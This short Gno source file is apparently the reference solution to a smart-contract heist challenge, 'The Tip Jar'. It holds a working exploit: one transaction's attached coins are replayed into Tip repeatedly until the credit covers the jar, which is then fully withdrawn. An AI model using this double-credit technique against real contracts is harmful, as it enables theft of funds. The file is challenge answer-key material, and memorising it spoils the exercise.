// Package heist01 is the reference exploit for Cask 1, The Tip Jar.
// SPOILER: one transaction's coins, credited again and again.
package heist01

import (
	"chain/runtime/unsafe"

	tipjar "gno.land/r/nym-tavernheist001/cellar/tipjar/v0"
)

// Run must be called with coins attached (-send). It reads the envelope so the
// chain accepts the payment, replays it into Tip until the credit covers the
// jar, then withdraws everything.
func Run(cur realm) {
	me := cur.Previous().Address()
	sent := unsafe.OriginSend().AmountOf("ugnot")
	if sent <= 0 {
		panic("call Run with -send")
	}
	for credit := int64(0); credit < tipjar.JarBalance(me); credit += sent {
		tipjar.Tip(cross(cur))
	}
	tipjar.Withdraw(cross(cur))
}
